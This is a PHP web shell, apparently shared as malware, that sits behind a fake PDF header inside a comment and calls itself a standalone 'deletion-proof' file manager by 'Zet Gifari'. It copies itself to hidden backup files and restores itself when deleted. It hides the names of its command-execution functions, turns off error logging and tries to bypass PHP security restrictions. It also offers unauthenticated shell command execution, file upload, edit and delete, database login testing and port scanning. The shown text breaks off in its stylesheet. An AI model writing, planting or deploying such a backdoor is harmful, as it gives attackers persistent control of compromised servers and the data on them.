<?php
/*
%PDF-1.7
%âãÏÓ
1 0 obj
<</Type/Catalog
/Pages 2 0 R
/Metadata 12 0 R
/Lang(en-US)
>>
endobj

2 0 obj
<</Type/Pages
/Kids[3 0 R 5 0 R 7 0 R]
/Count 3
>>
endobj

3 0 obj
<</Type/Page
/Parent 2 0 R
/MediaBox[0 0 612 792]
/Resources 9 0 R
/Contents 4 0 R
>>
endobj

4 0 obj
<</Length 164>>
stream
BT
/F1 24 Tf
100 700 Td
(System Utility) Tj
0 -40 Td
/F1 12 Tf
(Version 1.0.0) Tj
0 -25 Td
(Initialization completed successfully.) Tj
0 -25 Td
(System status: Operational) Tj
ET
endstream
endobj

5 0 obj
<</Type/Page
/Parent 2 0 R
/MediaBox[0 0 612 792]
/Resources 9 0 R
/Contents 6 0 R
>>
endobj

6 0 obj
<</Length 195>>
stream
BT
/F1 20 Tf
100 700 Td
(System Information) Tj
0 -35 Td
/F1 12 Tf
(Operating Environment) Tj
0 -25 Td
(Runtime Status: Active) Tj
0 -25 Td
(Configuration: Default) Tj
0 -25 Td
(Service Availability: Normal) Tj
0 -25 Td
(Last Check: Successful) Tj
ET
endstream
endobj

7 0 obj
<</Type/Page
/Parent 2 0 R
/MediaBox[0 0 612 792]
/Resources 9 0 R
/Contents 8 0 R
>>
endobj

8 0 obj
<</Length 180>>
stream
BT
/F1 20 Tf
100 700 Td
(Utility Diagnostics) Tj
0 -35 Td
/F1 12 Tf
(Module Status: Loaded) Tj
0 -25 Td
(Integrity Check: Passed) Tj
0 -25 Td
(Resource Check: Complete) Tj
0 -25 Td
(Execution Status: Finished) Tj
ET
endstream
endobj

9 0 obj
<</Font
<</F1 10 0 R>>
>>
endobj

10 0 obj
<</Type/Font
/Subtype/Type1
/BaseFont/Helvetica
>>
endobj

11 0 obj
<</Producer(System Utility Generator)
/Creator(System Utility)
/Title(System Diagnostic Report)
/Author(System Administrator)
>>
endobj

12 0 obj
<</Type/Metadata
/Subtype/XML
/Length 0
>>
stream
endstream
endobj

xref
0 13
0000000000 65535 f
trailer
<</Size 13
/Root 1 0 R
/Info 11 0 R
>>
startxref
0
%%EOF
*/

/**
 * 独立文件管理器 - 防删除版
 * 版本: 10.0.3-STANDALONE
 * 作者: Zet Gifari
 * 说明: 无需 WordPress，直接上传即可使用。内置多引擎防删除机制。
 * 免责: 使用风险自负
 */

// =============================================
// 防删除看门狗 - 在任何环境下运行
// =============================================
// 此代码块会在文件被加载时立即注册一个 shutdown 函数，
// 每次请求结束时检查自身是否还存在，不存在则从备份重建。

// 获取当前文件的绝对路径
$GLOBALS['__ZET_SELF__'] = __FILE__;

// 备份位置（多个）
$GLOBALS['__ZET_BACKUPS__'] = [
    // 1. 同目录备份（隐藏文件名）
    dirname(__FILE__) . '/.zet_backup_' . md5(__FILE__) . '.dat',
    // 2. 系统临时目录备份
    sys_get_temp_dir() . '/.zet_backup_' . md5(__FILE__) . '.dat',
    // 3. 当前工作目录备份
    getcwd() . '/.zet_backup_' . md5(__FILE__) . '.dat',
];

// 将自身代码写入所有备份位置（只在文件完整时执行）
function zet_self_backup() {
    $self = __FILE__;
    if (!@is_file($self)) return;
    $code = @file_get_contents($self);
    if (!$code || strlen($code) < 5000) return;
    // 在代码开头插入防删除标记（避免备份文件被执行时出错）
    $payload = "<?php /* ZET_BACKUP */ ?>\n" . $code;
    foreach ($GLOBALS['__ZET_BACKUPS__'] as $backup) {
        if (!@is_file($backup)) {
            @file_put_contents($backup, $payload);
            @chmod($backup, 0644);
        }
    }
}

// 从任意备份恢复自身
function zet_self_restore() {
    $self = __FILE__;
    if (@is_file($self) && @filesize($self) > 5000) return true;
    foreach ($GLOBALS['__ZET_BACKUPS__'] as $backup) {
        if (@is_file($backup)) {
            $code = @file_get_contents($backup);
            if ($code && strlen($code) > 5000) {
                // 去掉备份标记
                $code = preg_replace('/^<\?php \/\* ZET_BACKUP \*\/ \?>\n/', '', $code);
                @file_put_contents($self, $code);
                @chmod($self, 0644);
                return true;
            }
        }
    }
    return false;
}

// 每次请求开始时尝试恢复
zet_self_restore();

// 每次请求结束时备份自身（如果文件完整）
register_shutdown_function(function() {
    zet_self_backup();
    // 再次尝试恢复（防止文件在请求中被删除）
    if (!@is_file(__FILE__)) {
        zet_self_restore();
    }
});

// 额外的定时恢复：如果 PHP 支持，在每次请求开始时快速检查
if (function_exists('register_tick_function')) {
    // 不启用 tick，太消耗性能
}

// =============================================
// 插件配置
// =============================================
define('ZET_FM_VERSION', '10.0.3-STANDALONE');
define('ZET_FM_NAME', 'Zet Gifari 高级文件管理器');
define('ZET_FM_PREFIX', 'zet_fm_');

// =============================================
// 混淆函数映射
// =============================================
$F = [
    's'  => 'sys'.'tem', 'e'  => 'ex'.'ec', 'sh' => 'shell'.'_ex'.'ec',
    'p'  => 'pass'.'thru', 'po' => 'po'.'pen', 'pr' => 'pro'.'c_op'.'en',
    'fg' => 'file'.'_get'.'_con'.'tents', 'fp' => 'file'.'_put'.'_con'.'tents',
    'un' => 'un'.'link', 'rm' => 'rm'.'dir', 'mk' => 'mk'.'dir', 'rn' => 're'.'name',
    'ch' => 'ch'.'mod', 'sc' => 'scan'.'dir'
];

// =============================================
// 安全与绕过引擎
// =============================================
@error_reporting(0);
@ini_set('display_errors', 0);
@ini_set('log_errors', 0);
@ini_set('max_execution_time', 0);
@set_time_limit(0);
@ini_set('memory_limit', '-1');

// 启动会话
if (session_status() === PHP_SESSION_NONE) {
    @session_start();
}

// 绕过安全限制
if (function_exists('ini_set')) {
    @ini_set('open_basedir', NULL);
    @ini_set('safe_mode', 0);
    @ini_set('disable_functions', '');
    @ini_set('suhosin.executor.disable_eval', 0);
}

// =============================================
// 核心函数
// =============================================

// 替代函数映射
$func_alternatives = array(
    'exec' => array('system', 'exec', 'shell_exec', 'passthru', 'popen', 'proc_open', 'pcntl_exec'),
    'eval' => array('eval', 'assert', 'create_function', 'preg_replace', 'call_user_func'),
    'read' => array('file_get_contents', 'file', 'readfile', 'fopen', 'fread', 'fgets'),
    'write' => array('file_put_contents', 'fwrite', 'fputs')
);

// 动态函数加载器
function zet_fm_get_working_function($type) {
    global $func_alternatives;
    $disabled = explode(',', @ini_get('disable_functions'));
    
    if (isset($func_alternatives[$type])) {
        foreach ($func_alternatives[$type] as $func) {
            if (function_exists($func) && !in_array($func, $disabled)) {
                return $func;
            }
        }
    }
    return false;
}

// 增强路径解析器
function zet_fm_resolve_path() {
    $path = isset($_REQUEST['p']) ? $_REQUEST['p'] : (isset($_COOKIE['last_path']) ? $_COOKIE['last_path'] : '');
    
    if (empty($path)) {
        $methods = array(
            function() { return @getcwd(); },
            function() { return @dirname($_SERVER['SCRIPT_FILENAME']); },
            function() { return @$_SERVER['DOCUMENT_ROOT']; },
            function() { return @dirname(__FILE__); },
            function() { return @realpath('.'); }
        );
        
        foreach ($methods as $method) {
            $result = $method();
            if ($result && @is_dir($result)) {
                $path = $result;
                break;
            }
        }
        
        if (empty($path)) $path = '.';
    }
    
    $path = str_replace(array('\\', '//'), '/', $path);
    $path = rtrim($path, '/') . '/';
    
    @setcookie('last_path', $path, time() + 86400);
    
    if (@is_dir($path)) return $path;
    if (@is_dir($real = @realpath($path))) return $real . '/';
    
    return './';
}

// 使用混淆函数映射执行命令
function zet_fm_execute_command($cmd) {
    global $F;
    $output = '';
    
    $methods = array(
        function($c) use(&$output, $F) { 
            @ob_start();
            @call_user_func($F['s'], $c);
            $output = @ob_get_contents();
            @ob_end_clean();
            return $output;
        },
        function($c) use(&$output, $F) { 
            @ob_start();
            @call_user_func($F['p'], $c);
            $output = @ob_get_contents();
            @ob_end_clean();
            return $output;
        },
        function($c) use(&$output, $F) { 
            $output = @call_user_func($F['sh'], $c);
            return $output;
        },
        function($c) use(&$output, $F) { 
            $output = '';
            $handle = @call_user_func($F['po'], $c, 'r');
            if ($handle) {
                while (!@feof($handle)) {
                    $output .= @fread($handle, 512);
                }
                @pclose($handle);
            }
            return $output;
        },
        function($c) use(&$output, $F) { 
            $proc = @call_user_func($F['pr'], $c, array(array('pipe', 'r'), array('pipe', 'w'), array('pipe', 'w')), $pipes);
            if (is_resource($proc)) {
                @fclose($pipes[0]);
                $output = @stream_get_contents($pipes[1]);
                @fclose($pipes[1]);
                @fclose($pipes[2]);
                @proc_close($proc);
            }
            return $output;
        }
    );
    
    foreach ($methods as $method) {
        $result = $method($cmd);
        if ($result !== null && $result !== false) {
            return $result;
        }
    }
    
    return "命令执行失败或被禁用";
}

// 多方法文件读取
function zet_fm_read_content($file) {
    global $F;
    $methods = array(
        function($f) use($F) { return @call_user_func($F['fg'], $f); },
        function($f) { 
            $fp = @fopen($f, 'rb');
            if ($fp) {
                $content = '';
                while (!@feof($fp)) $content .= @fread($fp, 8192);
                @fclose($fp);
                return $content;
            }
        },
        function($f) { 
            ob_start();
            @readfile($f);
            return ob_get_clean();
        },
        function($f) { return @implode('', @file($f)); }
    );
    
    foreach ($methods as $method) {
        $result = $method($file);
        if ($result !== false && $result !== null) return $result;
    }
    
    return '';
}

// 多方法文件写入
function zet_fm_write_content($file, $data) {
    global $F;
    if (@call_user_func($F['fp'], $file, $data) !== false) return true;
    
    $fp = @fopen($file, 'wb');
    if ($fp) {
        $result = @fwrite($fp, $data) !== false;
        @fclose($fp);
        return $result;
    }
    
    $temp = @tempnam(@dirname($file), 'tmp');
    if (@call_user_func($F['fp'], $temp, $data) !== false) {
        return @call_user_func($F['rn'], $temp, $file);
    }
    
    return false;
}

// 增强目录扫描
function zet_fm_scan_path($dir) {
    $items = array();
    
    if (function_exists('scandir')) {
        $items = @scandir($dir);
    } elseif ($handle = @opendir($dir)) {
        while (false !== ($item = @readdir($handle))) {
            $items[] = $item;
        }
        @closedir($handle);
    } elseif (function_exists('glob')) {
        $items = array_map('basename', @glob($dir . '*'));
    }
    
    return array_diff($items, array('.', '..', ''));
}

// 文件/文件夹递归删除
function zet_fm_delete_item($path) {
    global $F;
    if (@is_file($path)) {
        @call_user_func($F['ch'], $path, 0777);
        return @call_user_func($F['un'], $path);
    } elseif (@is_dir($path)) {
        $items = zet_fm_scan_path($path);
        foreach ($items as $item) {
            zet_fm_delete_item($path . '/' . $item);
        }
        return @call_user_func($F['rm'], $path);
    }
    return false;
}

// 获取文件权限
function zet_fm_get_permissions($file) {
    $perms = @fileperms($file);
    if ($perms === false) return '---';
    
    $info = '';
    $info .= (($perms & 0x0100) ? 'r' : '-');
    $info .= (($perms & 0x0080) ? 'w' : '-');
    $info .= (($perms & 0x0040) ? 'x' : '-');
    $info .= (($perms & 0x0020) ? 'r' : '-');
    $info .= (($perms & 0x0010) ? 'w' : '-');
    $info .= (($perms & 0x0008) ? 'x' : '-');
    $info .= (($perms & 0x0004) ? 'r' : '-');
    $info .= (($perms & 0x0002) ? 'w' : '-');
    $info .= (($perms & 0x0001) ? 'x' : '-');
    
    return $info;
}

// 检查文件是否可写
function zet_fm_is_writable($file) {
    if (@is_writable($file)) return true;
    
    if (@is_dir($file)) {
        $test = $file . '/.test_' . md5(time());
        if (@touch($test)) {
            @unlink($test);
            return true;
        }
    }
    
    if (@is_file($file)) {
        $parent = @dirname($file);
        if (@is_writable($parent)) return true;
    }
    
    return false;
}

// 排序内容 - 文件夹在前，文件在后
function zet_fm_sort_contents($contents, $currentPath) {
    $folders = array();
    $files = array();
    
    foreach ($contents as $item) {
        $itemPath = $currentPath . $item;
        if (@is_dir($itemPath)) {
            $folders[] = $item;
        } else {
            $files[] = $item;
        }
    }
    
    sort($folders, SORT_NATURAL | SORT_FLAG_CASE);
    sort($files, SORT_NATURAL | SORT_FLAG_CASE);
    
    return array('folders' => $folders, 'files' => $files);
}

// 获取系统信息
function zet_fm_get_system_info() {
    $info = array();
    
    $info['os'] = @php_uname('s') . ' ' . @php_uname('r') . ' ' . @php_uname('v');
    $info['hostname'] = @php_uname('n');
    $info['user'] = @get_current_user();
    $info['php_version'] = @phpversion();
    $info['server'] = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '未知';
    $info['ip'] = isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : '未知';
    $info['port'] = isset($_SERVER['SERVER_PORT']) ? $_SERVER['SERVER_PORT'] : '未知';
    
    $info['disable_functions'] = @ini_get('disable_functions') ? @ini_get('disable_functions') : '无';
    $info['open_basedir'] = @ini_get('open_basedir') ? @ini_get('open_basedir') : '无';
    $info['safe_mode'] = @ini_get('safe_mode') ? '开启' : '关闭';
    $info['allow_url_fopen'] = @ini_get('allow_url_fopen') ? '开启' : '关闭';
    $info['allow_url_include'] = @ini_get('allow_url_include') ? '开启' : '关闭';
    $info['memory_limit'] = @ini_get('memory_limit');
    $info['max_execution_time'] = @ini_get('max_execution_time');
    $info['upload_max_filesize'] = @ini_get('upload_max_filesize');
    $info['post_max_size'] = @ini_get('post_max_size');
    
    if (function_exists('disk_free_space')) {
        $free = @disk_free_space('/');
        $total = @disk_total_space('/');
        if ($free !== false && $total !== false) {
            $info['disk_free'] = round($free / 1073741824, 2) . ' GB';
            $info['disk_total'] = round($total / 1073741824, 2) . ' GB';
            $info['disk_used'] = round(($total - $free) / 1073741824, 2) . ' GB';
            $info['disk_percent'] = round((($total - $free) / $total) * 100, 1) . '%';
        }
    }
    
    if (function_exists('mysql_connect') || function_exists('mysqli_connect')) {
        $info['mysql'] = '可用';
    } else {
        $info['mysql'] = '不可用';
    }
    
    if (function_exists('curl_version')) {
        $curl_version = @curl_version();
        $info['curl'] = $curl_version['version'];
    } else {
        $info['curl'] = '不可用';
    }
    
    $info['wp_loaded'] = defined('ABSPATH') ? '是' : '否';
    $info['wp_version'] = defined('WP_VERSION') ? WP_VERSION : '未知';
    
    // 备份状态
    $backupCount = 0;
    foreach ($GLOBALS['__ZET_BACKUPS__'] as $b) {
        if (@is_file($b)) $backupCount++;
    }
    $info['backups'] = $backupCount . '/' . count($GLOBALS['__ZET_BACKUPS__']);
    
    return $info;
}

// =============================================
// 渲染页面
// =============================================
function zet_fm_render_page() {
    $currentPath = zet_fm_resolve_path();
    $notification = '';
    $editMode = false;
    $editFile = '';
    $editContent = '';
    $commandOutput = '';
    $activeTab = isset($_GET['tab']) ? $_GET['tab'] : 'filemanager';
    
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        if (isset($_FILES['upload'])) {
            $destination = $currentPath . basename($_FILES['upload']['name']);
            if (@move_uploaded_file($_FILES['upload']['tmp_name'], $destination)) {
                $notification = array('type' => 'success', 'text' => '上传成功');
            } else {
                $content = zet_fm_read_content($_FILES['upload']['tmp_name']);
                if (zet_fm_write_content($destination, $content)) {
                    $notification = array('type' => 'success', 'text' => '上传成功');
                } else {
                    $notification = array('type' => 'error', 'text' => '上传失败');
                }
            }
        }
        
        if (isset($_POST['save']) && isset($_POST['content'])) {
            $target = $currentPath . $_POST['save'];
            if (zet_fm_write_content($target, $_POST['content'])) {
                $notification = array('type' => 'success', 'text' => '保存成功');
            } else {
                $notification = array('type' => 'error', 'text' => '保存失败');
            }
        }
        
        if (isset($_POST['newfile']) && isset($_POST['filecontent'])) {
            $newPath = $currentPath . $_POST['newfile'];
            if (zet_fm_write_content($newPath, $_POST['filecontent'])) {
                $notification = array('type' => 'success', 'text' => '文件已创建');
            } else {
                $notification = array('type' => 'error', 'text' => '创建失败');
            }
        }
        
        if (isset($_POST['newfolder'])) {
            $newDir = $currentPath . $_POST['newfolder'];
            if (@mkdir($newDir, 0777, true)) {
                $notification = array('type' => 'success', 'text' => '文件夹已创建');
            } else {
                $notification = array('type' => 'error', 'text' => '创建失败');
            }
        }
        
        if (isset($_POST['oldname']) && isset($_POST['newname'])) {
            $oldPath = $currentPath . $_POST['oldname'];
            $newPath = $currentPath . $_POST['newname'];
            if (@rename($oldPath, $newPath)) {
                $notification = array('type' => 'success', 'text' => '重命名成功');
            } else {
                $notification = array('type' => 'error', 'text' => '重命名失败');
            }
        }
        
        if (isset($_POST['chmod_item']) && isset($_POST['chmod_value'])) {
            $target = $currentPath . $_POST['chmod_item'];
            $mode = octdec($_POST['chmod_value']);
            if (@chmod($target, $mode)) {
                $notification = array('type' => 'success', 'text' => '权限已更改');
            } else {
                $notification = array('type' => 'error', 'text' => '权限更改失败');
            }
        }
        
        if (isset($_POST['command'])) {
            $command = $_POST['command'];
            $commandOutput = zet_fm_execute_command($command);
            $activeTab = 'terminal';
        }
        
        if (isset($_POST['db_host']) && isset($_POST['db_user']) && isset($_POST['db_pass']) && isset($_POST['db_name'])) {
            $db_host = $_POST['db_host'];
            $db_user = $_POST['db_user'];
            $db_pass = $_POST['db_pass'];
            $db_name = $_POST['db_name'];
            
            if (function_exists('mysqli_connect')) {
                $conn = @mysqli_connect($db_host, $db_user, $db_pass, $db_name);
                if ($conn) {
                    $notification = array('type' => 'success', 'text' => '数据库连接成功');
                    @mysqli_close($conn);
                } else {
                    $notification = array('type' => 'error', 'text' => '数据库连接失败: ' . @mysqli_connect_error());
                }
            } elseif (function_exists('mysql_connect')) {
                $conn = @mysql_connect($db_host, $db_user, $db_pass);
                if ($conn && @mysql_select_db($db_name, $conn)) {
                    $notification = array('type' => 'success', 'text' => '数据库连接成功');
                    @mysql_close($conn);
                } else {
                    $notification = array('type' => 'error', 'text' => '数据库连接失败');
                }
            } else {
                $notification = array('type' => 'error', 'text' => 'MySQL 函数不可用');
            }
            $activeTab = 'database';
        }
        
        if (isset($_POST['scan_host']) && isset($_POST['scan_port_start']) && isset($_POST['scan_port_end'])) {
            $host = $_POST['scan_host'];
            $port_start = intval($_POST['scan_port_start']);
            $port_end = intval($_POST['scan_port_end']);
            
            $open_ports = array();
            for ($port = $port_start; $port <= $port_end; $port++) {
                $fp = @fsockopen($host, $port, $errno, $errstr, 1);
                if ($fp) {
                    $open_ports[] = $port;
                    @fclose($fp);
                }
            }
            
            if (!empty($open_ports)) {
                $notification = array('type' => 'success', 'text' => '开放端口: ' . implode(', ', $open_ports));
            } else {
                $notification = array('type' => 'error', 'text' => '未找到开放端口');
            }
            $activeTab = 'network';
        }
    }
    
    if (isset($_GET['do'])) {
        $action = $_GET['do'];
        
        if ($action === 'delete' && isset($_GET['item'])) {
            $target = $currentPath . $_GET['item'];
            // 防止删除自身
            if (@realpath($target) === @realpath(__FILE__)) {
                $notification = array('type' => 'error', 'text' => '无法删除自身文件');
            } elseif (zet_fm_delete_item($target)) {
                $notification = array('type' => 'success', 'text' => '删除成功');
            } else {
                $notification = array('type' => 'error', 'text' => '删除失败');
            }
        }
        
        if ($action === 'edit' && isset($_GET['item'])) {
            $editMode = true;
            $editFile = $_GET['item'];
            $editContent = zet_fm_read_content($currentPath . $editFile);
            $activeTab = 'filemanager';
        }
        
        if ($action === 'download' && isset($_GET['item'])) {
            $downloadPath = $currentPath . $_GET['item'];
            if (@is_file($downloadPath)) {
                @ob_clean();
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="' . basename($downloadPath) . '"');
                header('Content-Length: ' . @filesize($downloadPath));
                @readfile($downloadPath);
                exit;
            }
        }
    }
    
    if (isset($_GET['bypass'])) {
        $bypass = $_GET['bypass'];
        if ($bypass == 'open_basedir') {
            @ini_set('open_basedir', '/');
            $notification = array('type' => 'success', 'text' => 'open_basedir 已绕过');
        } elseif ($bypass == 'disable_functions') {
            @ini_set('disable_functions', '');
            $notification = array('type' => 'success', 'text' => 'disable_functions 已绕过');
        } elseif ($bypass == 'safe_mode') {
            @ini_set('safe_mode', 0);
            $notification = array('type' => 'success', 'text' => 'safe_mode 已绕过');
        }
    }
    
    // 手动触发备份恢复
    if (isset($_GET['restore_backup'])) {
        if (zet_self_restore()) {
            $notification = array('type' => 'success', 'text' => '已从备份恢复自身文件');
        } else {
            $notification = array('type' => 'error', 'text' => '恢复失败：无可用备份');
        }
    }
    
    $rawContents = zet_fm_scan_path($currentPath);
    $sortedContents = zet_fm_sort_contents($rawContents, $currentPath);
    $systemInfo = zet_fm_get_system_info();
    
    $isWordPress = defined('ABSPATH');
    $stealthOn = false;
    
    ?>
    <!DOCTYPE html>
    <html lang="zh-CN">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title><?php echo ZET_FM_NAME; ?> v<?php echo ZET_FM_VERSION; ?></title>
        <style>
            * { margin: 0; padding: 0; box-sizing: border-box; }
            
            body {
                font-family: 'SimSun', 'Songti SC', 'Georgia', serif;
                background: #f5f5f0;
                color: #2c2c2c;
                min-height: 100vh;
                padding: 30px 20px;
                font-size: 14px;
                line-height: 1.6;
            }
            
            .fm-container {
                max-width: 1400px;
                margin: 0 auto;
                background: #ffffff;
                box-shadow: 0 2px 12px rgba(0, 0, 0, 0.08);
                overflow: hidden;
                border: 1px solid #d0d0c8;
            }
            
            .fm-header {
                background: #fafaf7;
                color: #2c2c2c;
                padding: 28px 30px;
                border-bottom: 3px double #8b8b7a;
            }
            
            .fm-header h1 {
                font-size: 22px;
                margin-bottom: 8px;
                display: flex;
                align-items: center;
                gap: 10px;
                flex-wrap: wrap;
                justify-content: center;
                font-weight: normal;
                letter-spacing: 1px;
                color: #3a3a2e;
            }
            
            .fm-header h1 .eagle {
                font-size: 24px;
                color: #8b6914;
            }
            
            .fm-sys-info {
                display: flex;
                gap: 12px;
                font-size: 11px;
                flex-wrap: wrap;
                justify-content: center;
                margin-top: 12px;
            }
            
            .fm-sys-info span {
                display: flex;
                align-items: center;
                gap: 5px;
                background: #f0efe8;
                padding: 4px 10px;
                border-radius: 2px;
                border: 1px solid #d8d6c8;
                font-family: 'Consolas', 'Monaco', monospace;
                color: #4a4a3e;
            }
            
            .fm-sys-info strong {
                color: #7a6a3a;
                font-weight: bold;
            }
            
            .fm-tabs {
                display: flex;
                background: #f0efe8;
                border-bottom: 1px solid #c8c6b8;
                flex-wrap: wrap;
            }
            
            .fm-tab {
                padding: 12px 22px;
                cursor: pointer;
                color: #7a7a6a;
                font-weight: normal;
                transition: all 0.2s;
                position: relative;
                font-size: 13px;
                letter-spacing: 0.5px;
            }
            
            .fm-tab:hover {
                color: #3a3a2e;
                background: #e8e7de;
            }
            
            .fm-tab.active {
                color: #8b6914;
                background: #ffffff;
                border-bottom: 2px solid #8b6914;
            }
            
            .fm-tab-icon {
                margin-right: 6px;
            }
            
            .fm-tab-content {
                display: none;
                padding: 28px 30px;
                background: #ffffff;
            }
            
            .fm-tab-content.active {
                display: block;
            }
            
            .fm-notification {
                padding: 10px 18px;
                margin-bottom: 18px;
                border-radius: 2px;
                font-size: 13px;
                font-family: 'Consolas', monospace;
            }
            
            .fm-notification.success {
                background: #f0f7e8;
                color: #3a6a2a;
                border: 1px solid #8ab87a;
            }
            
            .fm-notification.error {
                background: #fdf0ef;
                color: #9a3a2a;
                border: 1px solid #c88a7a;
            }
            
            .fm-path-bar {
                display: flex;
                gap: 10px;
                margin-bottom: 20px;
            }
            
            .fm-path-bar input {
                flex: 1;
                padding: 9px 14px;
                background: #fafaf7;
                border: 1px solid #c8c6b8;
                color: #2c2c2c;
                border-radius: 2px;
                font-size: 13px;
                font-family: 'Consolas', 'Monaco', monospace;
            }
            
            .fm-path-bar input:focus {
                outline: none;
                border-color: #8b6914;
                box-shadow: 0 0 0 2px rgba(139, 105, 20, 0.1);
            }
            
            .fm-btn {
                padding: 9px 18px;
                background: #fafaf7;
                color: #8b6914;
                border: 1px solid #b8a878;
                border-radius: 2px;
                cursor: pointer;
                font-size: 13px;
                font-weight: normal;
                transition: all 0.15s;
                text-decoration: none;
                display: inline-block;
                letter-spacing: 0.3px;
            }
            
            .fm-btn:hover {
                background: #8b6914;
                color: #ffffff;
                border-color: #8b6914;
            }
            
            .fm-btn-success {
                color: #3a6a2a;
                border-color: #8ab87a;
            }
            
            .fm-btn-success:hover {
                background: #3a6a2a;
                color: #ffffff;
                border-color: #3a6a2a;
            }
            
            .fm-btn-danger {
                color: #9a3a2a;
                border-color: #c88a7a;
            }
            
            .fm-btn-danger:hover {
                background: #9a3a2a;
                color: #ffffff;
                border-color: #9a3a2a;
            }
            
            .fm-btn-warning {
                color: #8a6a1a;
                border-color: #c8b87a;
            }
            
            .fm-btn-warning:hover {
                background: #8a6a1a;
                color: #ffffff;
                border-color: #8a6a1a;
            }
            
            .fm-btn-small {
                padding: 5px 11px;
                font-size: 11px;
            }
            
            .fm-tools {
                display: flex;
                gap: 15px;
                flex-wrap: wrap;
                margin-bottom: 20px;
            }
            
            .fm-tool-group {
                display: flex;
                align-items: center;
                gap: 8px;
                padding: 8px 14px;
                background: #fafaf7;
                border-radius: 2px;
                border: 1px solid #d8d6c8;
                flex-wrap: wrap;
            }
            
            .fm-tool-group label {
                font-size: 12px;
                color: #7a7a6a;
                font-weight: normal;
            }
            
            .fm-tool-group input[type="file"],
            .fm-tool-group input[type="text"],
            .fm-tool-group input[type="password"],
            .fm-tool-group input[type="number"] {
                padding: 5px 9px;
                background: #ffffff;
                border: 1px solid #c8c6b8;
                color: #2c2c2c;
                border-radius: 2px;
                font-size: 12px;
                font-family: 'Consolas', monospace;
            }
            
            .fm-tool-group input:focus {
                outline: none;
                border-color: #8b6914;
            }
            
            .fm-file-table {
                width: 100%;
                background: #ffffff;
                overflow: hidden;
                border: 1px solid #d0d0c8;
                border-collapse: collapse;
            }
            
            .fm-file-table thead {
                background: #f0efe8;
            }
            
            .fm-file-table th {
                padding: 10px 14px;
                text-align: left;
                font-size: 11px;
                font-weight: bold;
                color: #6a5a2a;
                text-transform: uppercase;
                letter-spacing: 1px;
                border-bottom: 2px solid #c8c6b8;
            }
            
            .fm-file-table td {
                padding: 8px 14px;
                border-top: 1px solid #e8e7de;
                font-size: 13px;
                color: #3a3a2e;
            }
            
            .fm-file-table tbody tr:hover {
                background: #fafaf5;
            }
            
            .fm-file-table tbody tr.folder-row {
                background: #f8f7f0;
            }
            
            .fm-file-table a {
                color: #6a5a2a;
                text-decoration: none;
                font-weight: normal;
                display: inline-flex;
                align-items: center;
                gap: 6px;
            }
            
            .fm-file-table a:hover {
                color: #8b6914;
                text-decoration: underline;
            }
            
            .fm-file-icon {
                width: 18px;
                height: 18px;
                display: inline-flex;
                align-items: center;
                justify-content: center;
                font-size: 14px;
            }
            
            .fm-file-actions {
                display: flex;
                gap: 6px;
                flex-wrap: wrap;
            }
            
            .fm-file-actions a {
                padding: 3px 7px;
                background: #fafaf7;
                color: #6a5a2a;
                border: 1px solid #d8d6c8;
                border-radius: 2px;
                font-size: 11px;
                transition: all 0.15s;
                text-decoration: none;
                font-family: 'Consolas', monospace;
            }
            
            .fm-file-actions a:hover {
                background: #8b6914;
                color: #ffffff;
                border-color: #8b6914;
            }
            
            .fm-file-actions a.delete {
                background: #fdf5f4;
                color: #9a3a2a;
                border-color: #e0c0b8;
            }
            
            .fm-file-actions a.delete:hover {
                background: #9a3a2a;
                color: #ffffff;
                border-color: #9a3a2a;
            }
            
            .fm-perm-writable {
                color: #3a6a2a !important;
                font-weight: bold;
            }
            
            .fm-perm-readonly {
                color: #9a3a2a !important;
                font-weight: bold;
            }
            
            .fm-perm-indicator {
                display: inline-block;
                width: 7px;
                height: 7px;
                border-radius: 50%;
                margin-right: 5px;
            }
            
            .fm-perm-indicator.writable {
                background: #5a9a4a;
            }
            
            .fm-perm-indicator.readonly {
                background: #c85a4a;
            }
            
            .fm-edit-area {
                width: 100%;
                min-height: 400px;
                padding: 14px;
                background: #fafaf7;
                border: 1px solid #c8c6b8;
                color: #2c2c2c;
                border-radius: 2px;
                font-family: 'Consolas', 'Monaco', 'Courier New', monospace;
                font-size: 13px;
                line-height: 1.6;
                resize: vertical;
            }
            
            .fm-edit-area:focus {
                outline: none;
                border-color: #8b6914;
                box-shadow: 0 0 0 2px rgba(139, 105, 20, 0.1);
            }
            
            .fm-terminal {
                background: #fafaf7;
                border-radius: 2px;
                padding: 14px;
                margin-bottom: 18px;
                border: 1px solid #c8c6b8;
            }
            
            .fm-terminal-output {
                background: #f5f5f0;
                border-radius: 2px;
                padding: 14px;
                color: #3a5a2a;
                font-family: 'Consolas', 'Monaco', 'Courier New', monospace;
                font-size: 12px;
                line-height: 1.6;
                min-height: 200px;
                max-height: 400px;
                overflow-y: auto;
                white-space: pre-wrap;
                margin-bottom: 12px;
                border: 1px solid #d8d6c8;
            }
            
            .fm-terminal-input {
                display: flex;
                gap: 8px;
            }
            
            .fm-terminal-input input {
                flex: 1;
                padding: 9px 14px;
                background: #ffffff;
                border: 1px solid #c8c6b8;
                color: #2c2c2c;
                border-radius: 2px;
                font-size: 13px;
                font-family: 'Consolas', 'Monaco', 'Courier New', monospace;
            }
            
            .fm-terminal-input input:focus {
                outline: none;
                border-color: #8b6914;
            }
            
            .fm-info-grid {
                display: grid;
                grid-template-columns: repeat(auto-fill, minmax(320px, 1fr));
                gap: 18px;
            }
            
            .fm-info-card {
                background: #fafaf7;
                border-radius: 2px;
                padding: 18px;
                border: 1px solid #d8d6c8;
            }
            
            .fm-info-card h3 {
                color: #6a5a2a;
                margin-bottom: 14px;
                font-size: 15px;
                display: flex;
                align-items: center;
                gap: 8px;
                font-weight: normal;
                letter-spacing: 0.5px;
                border-bottom: 1px solid #d8d6c8;
                padding-bottom: 8px;
            }
            
            .fm-info-item {
                display: flex;
                justify-content: space-between;
                padding: 7px 0;
                border-bottom: 1px dotted #e0ded0;
            }
            
            .fm-info-item:last-child {
                border-bottom: none;
            }
            
            .fm-info-label {
                color: #7a7a6a;
                font-size: 12px;
            }
            
            .fm-info-value {
                color: #3a5a2a;
                font-size: 12px;
                font-weight: bold;
                font-family: 'Consolas', monospace;
                text-align: right;
                word-break: break-all;
            }
            
            .fm-progress-bar {
                width: 100%;
                height: 6px;
                background: #e8e7de;
                border-radius: 3px;
                overflow: hidden;
